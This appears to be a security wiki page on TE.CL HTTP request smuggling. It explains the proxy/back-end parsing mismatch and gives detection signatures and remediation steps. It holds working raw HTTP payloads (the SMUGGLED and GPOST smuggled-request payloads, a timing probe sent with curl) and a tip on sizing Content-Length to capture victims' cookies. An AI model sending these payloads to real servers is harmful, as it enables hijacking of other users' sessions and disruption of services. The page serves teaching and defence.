# TE.CL-Request-Smuggling

TE.CL is the mirror image of CL.TE: the front-end proxy frames the request using `Transfer-Encoding: chunked` and forwards the entire chunked stream, while the back-end server honours `Content-Length` and reads only a short prefix of it, leaving the remainder of the chunked stream to be parsed as the start of the next request.

> [!warning] Authorized use only
> TE.CL smuggling injects attacker-controlled bytes into **other people's connections**. A single probe can return one customer's data to another, break the site with `400` responses, or wedge a back-end connection pool. Test only systems you own or have explicit written authorisation to test, with request smuggling named in scope, and coordinate the window with the operator.

---

## Overview

Read the name as *front-end.back-end*: **T**ransfer-**E**ncoding is trusted by the front-end, **C**ontent-**L**ength by the back-end.

```text
Client ──(1 request, both CL and TE present)──> Front-end ──(reused keep-alive conn)──> Back-end
                                                trusts TE                              trusts CL
```

Here the front-end is the RFC-compliant one. It sees `Transfer-Encoding: chunked`, parses the chunked stream properly, reads chunks until the terminating `0` chunk, and forwards the whole thing — every chunk header, every chunk body, the terminator. The back-end is the broken hop: it ignores `Transfer-Encoding` and reads exactly the number of bytes declared by `Content-Length`. The attacker sets `Content-Length` **short** — typically just long enough to cover the first chunk-size line — so the back-end finishes its request while most of the chunked stream is still unread in the socket buffer.

That leftover is not junk. In a TE.CL attack the attacker puts a **complete, well-formed HTTP request inside a chunk body**, so the bytes the back-end finds next are a legitimate request line and headers. The back-end obediently processes them as request number two.

TE.CL is less common than CL.TE in the wild — most front-ends normalise on `Content-Length` — but it is the go-to variant whenever the front-end is a modern, RFC-9112-correct proxy sitting in front of an older or hand-rolled application server, or an application framework that never implemented chunked decoding at all.

> [!note] Why both variants must be tested
> A target that is immune to CL.TE is frequently vulnerable to TE.CL, because the two require *opposite* misbehaviour from the two hops. Never conclude "not vulnerable" after testing one direction. See [[Detecting-Request-Smuggling]].

---

## The parsing disagreement

| | Front-end (proxy / LB / CDN / WAF) | Back-end (application server) |
| --- | --- | --- |
| Framing header honoured | `Transfer-Encoding: chunked` | `Content-Length` |
| Body terminates at | the `0\r\n\r\n` terminating chunk | byte number *N* given by `Content-Length` |
| Bytes forwarded | the entire chunked stream, verbatim | — |
| Bytes consumed as this request | — | only the first *N* bytes (usually just the chunk-size line) |
| Leftover | none | the chunk body, the terminator, everything |
| Security consequence | it inspected the *decoded* body | it executed the chunk body as a **new request** |

Note the asymmetry with CL.TE: in CL.TE the leftover is whatever the attacker appends *after* the terminating chunk; in TE.CL the leftover is the chunk *content itself*. That makes TE.CL a natural fit for smuggling a full request, because a chunk body can be any length and can contain arbitrary bytes including CRLFs.

---

## Anatomy of a TE.CL request

The minimal proof-of-concept:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

```

With line terminators explicit, the body on the wire is:

```text
8 \r \n S M U G G L E D \r \n 0 \r \n \r \n
└chunk hdr┘└─ 8-byte chunk ─┘└─ terminating chunk ─┘
total = 18 bytes
```

- The front-end reads chunk header `8`, consumes eight bytes (`SMUGGLED`), reads the `0` chunk, sees the empty trailer, and declares the request complete. It forwards all eighteen bytes.
- The back-end honours `Content-Length: 3` and reads exactly three bytes: `8`, `\r`, `\n`. Request over.
- Fifteen bytes are left in the buffer: `SMUGGLED\r\n0\r\n\r\n`.
- The back-end parses `SMUGGLED\r\n…` as the request line of the next request, gets garbage, and typically returns `400` — but it has proven the desync.

Verify the arithmetic before sending:

```bash
python3 -c 'print(len(b"8\r\n"), len(b"8\r\nSMUGGLED\r\n0\r\n\r\n"))'
# 3 18
```

> [!important] Everything about this payload is fragile to helpful tooling
> `Content-Length: 3` is a lie by construction, and every HTTP client wants to fix it. Disable Burp Repeater's "Update Content-Length", use `curl --data-binary` with an explicit `-H 'Content-Length: 3'`, or write raw bytes to a socket. Some clients also refuse to send a body shorter than the declared chunk. See [[Request-Smuggling-Tooling]].

### What each hop sees

**1. What the client sends:**

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

```

**2. What the front-end forwards** — a valid chunked request, WAF-inspected against the *decoded* body `SMUGGLED`, passed onto a pooled connection unchanged:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

```

**3. What the back-end processes as request #1** — three body bytes, the string `8\r\n`, which most applications silently discard:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 3

8
```

**4. What is left in the back-end's buffer:**

```text
SMUGGLED\r\n0\r\n\r\n
```

**5. What the back-end reads as request #2** — the leftover, parsed as a fresh request line. `SMUGGLED` is not a valid method, so this yields a `400`. That is the detection signal; the exploit replaces it with a real request.

---

## Making the prefix a real request

Put a complete request inside the chunk body. This is the canonical TE.CL payload:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```

Two numbers carry the whole attack, and both must be exact:

```bash
python3 - <<'EOF'
chunk = (b"GPOST / HTTP/1.1\r\n"
         b"Content-Type: application/x-www-form-urlencoded\r\n"
         b"Content-Length: 15\r\n"
         b"\r\n"
         b"x=1")
print("chunk length:", len(chunk), "->", format(len(chunk), 'x'))   # 92 -> 5c
print("outer CL must cover:", len(b"5c\r\n"))                        # 4
EOF
```

- `5c` is hex for 92, the exact byte length of the chunk body from `GPOST` through `x=1`.
- `Content-Length: 4` covers exactly `5c\r\n`, so the back-end's first request ends immediately after the chunk-size line.

Walking it through:

- **Front-end**: valid chunked request, one 92-byte chunk plus terminator. Forwarded whole.
- **Back-end, request #1**: `POST /` with a 4-byte body of `5c\r\n`. Responds normally; the attacker gets this response.
- **Back-end, request #2**: reads the chunk body as a new request — `GPOST / HTTP/1.1` with a declared `Content-Length: 15`, of which only `x=1` (3 bytes) has arrived. It **blocks waiting for 12 more bytes**.
- **The next real user's request** arrives on that connection and supplies those bytes. Its request line and first headers are swallowed as the body of the attacker's `GPOST`.

```text
conn #7  ← POST /   (attacker, body "5c\r\n")                        → 200 to attacker
conn #7  ← GPOST /  (smuggled, body = "x=1" + 12 bytes of victim)    → 405 / error
conn #7  ← <victim's request line consumed; victim gets the GPOST response>
```

The deliberately malformed method `GPOST` is a marker: a `405 Method Not Allowed` or an "Unrecognized method GPOST" error in the response you receive is unambiguous evidence that your smuggled request reached the back-end. Some tests instead smuggle a valid method and detect the effect differently.

> [!tip] Tune `Content-Length: 15` to control how much of the victim you swallow
> The trailing `Content-Length` inside the smuggled request decides how many bytes of the *next* request get absorbed into its body. Too small and the victim's request resumes mid-line and 400s; large enough and you capture their headers — including `Cookie` — which is the basis of the request-capture attack in [[Exploiting-Request-Smuggling]].

---

## Confirming a TE.CL desync

### Step 1 — timing probe (safe, no victim impact)

The TE.CL probe makes the **back-end** block waiting for a body that will never be fully delivered:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 6
Transfer-Encoding: chunked

0

X
```

- The front-end parses chunked, hits the `0` terminating chunk, and considers the request finished **at byte 5** (`0\r\n\r\n`). The trailing `X` is outside the chunked body, so the front-end does not forward it.
- The back-end honours `Content-Length: 6`, receives only 5 bytes, and blocks waiting for the sixth. It stalls until its read timeout — typically 5–10 seconds against an instant baseline.

```bash
python3 -c 'print(len(b"0\r\n\r\n"), len(b"0\r\n\r\nX"))'
# 5 6   <- front-end forwards 5, back-end waits for 6

time curl -sk https://target.tld/ -o /dev/null -w '%{http_code}\n'     # baseline
time curl -sk https://target.tld/ \
  -H 'Transfer-Encoding: chunked' \
  -H 'Content-Length: 6' \
  --data-binary $'0\r\n\r\nX' \
  -o /dev/null -w '%{http_code}\n'                                     # TE.CL probe
```

> [!caution] The TE.CL timing probe is riskier than the CL.TE one
> If the *front-end* turns out to be the `Content-Length`-trusting hop (i.e. the target is CL.TE, not TE.CL), this payload can hang the front-end's read of your own connection and, in some architectures, disrupt other users. PortSwigger's guidance is to try the CL.TE probe first and only move to the TE.CL probe if it comes back clean. Run TE.CL probes at low volume and off-peak.

### Step 2 — differential confirmation on a shared connection

Send the `GPOST` payload above, then a benign follow-up request **on the same connection**:

```http
GET / HTTP/1.1
Host: vulnerable-website.com

```

On a vulnerable target the follow-up returns an error mentioning the method `GPOST` (commonly `405`, or a framework error page naming the unrecognised method) instead of the normal `200` homepage. Send the pair twice — the first attempt often warms a fresh connection and only the second shows the effect.

If nothing happens, adjust in this order: the chunk size hex (recount the bytes), the outer `Content-Length` (must cover exactly the chunk-size line and its CRLF), and the inner `Content-Length` (must exceed the bytes you actually supply).

---

## Impact

| Outcome | Mechanism | Severity driver |
| --- | --- | --- |
| Front-end control bypass | The proxy inspected a decoded body; the back-end executed a request line hidden inside it | Path allowlists, WAF rules and edge authorisation all become advisory |
| Victim request capture | The smuggled request's oversized inner `Content-Length` absorbs the next user's request line and headers | Cookies, `Authorization` headers, CSRF tokens read verbatim |
| Session hijack | Captured cookies replayed, or the smuggled request completed by the victim's own credentials | Full account takeover of arbitrary users |
| Response-queue poisoning | The smuggled request adds one response to the connection's queue, shifting every subsequent pairing | Sustained cross-user disclosure until the pool recycles |
| Web cache poisoning | A smuggled response is stored under another URL's cache key | Persistent XSS/redirect to every visitor — see [[Web-Cache-Poisoning]] |
| Denial of service | Blocked back-end reads hold pooled connections open; real users receive `400`/`405` | Availability damage from probing alone |

---

## Detection

### Front-end (proxy / CDN / LB) logs

- Requests presenting **both** `Content-Length` and `Transfer-Encoding`. RFC 9112 §6.1 requires a forwarding intermediary to remove `Content-Length` and process `Transfer-Encoding` first; if both survive into your logs, that is the vulnerability condition itself.
- A chunked request whose declared `Content-Length` is small and implausible (3, 4, 6) while the actual chunked stream is much larger — a direct fingerprint of the TE.CL payload shape.
- Chunk-size lines followed by chunk bodies that begin with an HTTP method token (`GET `, `POST `, `GPOST`, `HEAD `) — a request hidden inside a body.
- Latency outliers: a normally fast endpoint responding at 5–10 s, matching the probe's back-end read timeout.

### Back-end (application server) logs

The tell-tale is again **a request with no matching client**:

- Requests logged by the back-end that have **no correlating front-end log entry**. If the front-end stamps a request-ID header, the smuggled request carries none — a request-ID gap is conclusive.
- Per-connection request counters that disagree between hops: the back-end handled *n+1* logical requests on a connection the front-end sent *n* requests over. Instrument both and reconcile; this is the single most reliable detection.
- Unrecognised or nonsense methods in the access log — `GPOST`, `SMUGGLED`, or a method token that is clearly the tail of a previous body.
- `405 Method Not Allowed` or `400 Bad Request` responses attributed to legitimate authenticated sessions, clustered in time and originating from the front-end's IP.
- Requests whose `Content-Length` never gets satisfied, showing as abandoned/timed-out request slots and rising connection-pool occupancy.
- A logged request that carries a victim's `Cookie` but an attacker-shaped path — the identity pairing is implausible on its face.

### Network / WAF signatures

- Bytes remaining on the wire after a chunked stream's `0\r\n\r\n` terminator.
- A chunk body containing CRLF-CRLF followed by what parses as HTTP headers.
- Declared `Content-Length` smaller than the first chunk-size line plus its terminator, or smaller than the total chunked stream by a wide margin.

---

## Remediation

The fix is identical in kind to CL.TE — remove the ambiguity — but the responsible hop differs, so the priority order shifts.

1. **Reject ambiguous requests at the edge.** Any request carrying both `Content-Length` and `Transfer-Encoding`, or duplicates of either, gets `400 Bad Request` and the connection is closed. This kills TE.CL and CL.TE together and is the only control that generalises.
2. **Fix the back-end's chunked support.** TE.CL exists because the back-end ignores `Transfer-Encoding`. Either implement chunked decoding correctly (per RFC 9112 §6.3, `Transfer-Encoding` wins and `Content-Length` is discarded) or configure the back-end to reject any request bearing `Transfer-Encoding` it cannot process, rather than silently falling back to `Content-Length`.
3. **Normalise before forwarding.** Have the front-end fully de-chunk the body and emit a single accurate `Content-Length` downstream, stripping `Transfer-Encoding` entirely. The back-end then has nothing to disagree about, and a back-end that only ever sees `Content-Length` cannot be desynchronised by chunking.
4. **Use HTTP/2 end to end.** Binary length-prefixed framing removes the CL/TE choice. Where an h2-to-h1 downgrade is unavoidable, treat the downgrade layer as a hostile trust boundary — see [[HTTP-2-Desync-Attacks]].
5. **Disable back-end connection reuse** or bind each pooled connection to one downstream request. The parser differential remains, but a leftover prefix can then only ever contaminate the attacker's own next request.
6. **Close the connection on any framing anomaly.** On a short body, a non-hex chunk size, trailing bytes after the terminating chunk, or a `Content-Length`/chunk-length mismatch, tear down the connection rather than resetting the parser.
7. **Cap and time out unsatisfied bodies aggressively.** A back-end blocking indefinitely on an under-delivered `Content-Length` is what makes the victim's request get absorbed. A short body-read timeout that closes rather than reuses the connection substantially shrinks the window.
8. **Unify the parser pairing.** Record the exact front-end/back-end software and versions in the finding — the vendor pairing, not either product alone, is the root cause, and regression-test the pair after any upgrade.

---

## References

- [PortSwigger Web Security Academy — HTTP request smuggling](https://portswigger.net/web-security/request-smuggling)
- [PortSwigger Web Security Academy — Finding HTTP request smuggling vulnerabilities](https://portswigger.net/web-security/request-smuggling/finding)
- [PortSwigger Web Security Academy — Exploiting HTTP request smuggling vulnerabilities](https://portswigger.net/web-security/request-smuggling/exploiting)
- [PortSwigger Research — James Kettle, "HTTP Desync Attacks: Request Smuggling Reborn" (2019)](https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn)
- [RFC 9112 §6.1 — Transfer-Encoding](https://www.rfc-editor.org/rfc/rfc9112#section-6.1)
- [RFC 9112 §7.1 — Chunked Transfer Coding](https://www.rfc-editor.org/rfc/rfc9112#section-7.1)
- [CWE-444 — Inconsistent Interpretation of HTTP Requests](https://cwe.mitre.org/data/definitions/444.html)
- [OWASP WSTG — Testing for HTTP Splitting/Smuggling (WSTG-INPV-15)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/15-Testing_for_HTTP_Splitting_Smuggling)

---

## Related

- [[HTTP-Request-Smuggling]] — the module hub covering the framing root cause and every variant.
- [[CL.TE-Request-Smuggling]] — the mirror-image variant where the front-end trusts `Content-Length` instead.
- [[TE.TE-Request-Smuggling]] — obfuscating `Transfer-Encoding` so one hop stops seeing it, collapsing into TE.CL.
- [[Detecting-Request-Smuggling]] — probe ordering, timing methodology and the variant decision tree.
- [[Exploiting-Request-Smuggling]] — capturing victim requests via an oversized smuggled `Content-Length`.
- [[Request-Smuggling-Tooling]] — Burp Repeater setup, `smuggler.py` and raw-socket delivery.
- [[HTTP-2-Desync-Attacks]] — the same disagreement re-created by h2-to-h1 downgrade proxies.
- [[Request-Tunnelling]] — reusing a desync primitive to send requests the front-end never sees.
- [[Web-Cache-Poisoning]] — persisting a smuggled response under another URL's cache key.
- [[Burp-Suite]] — disabling automatic `Content-Length` recalculation and single-connection sequencing.
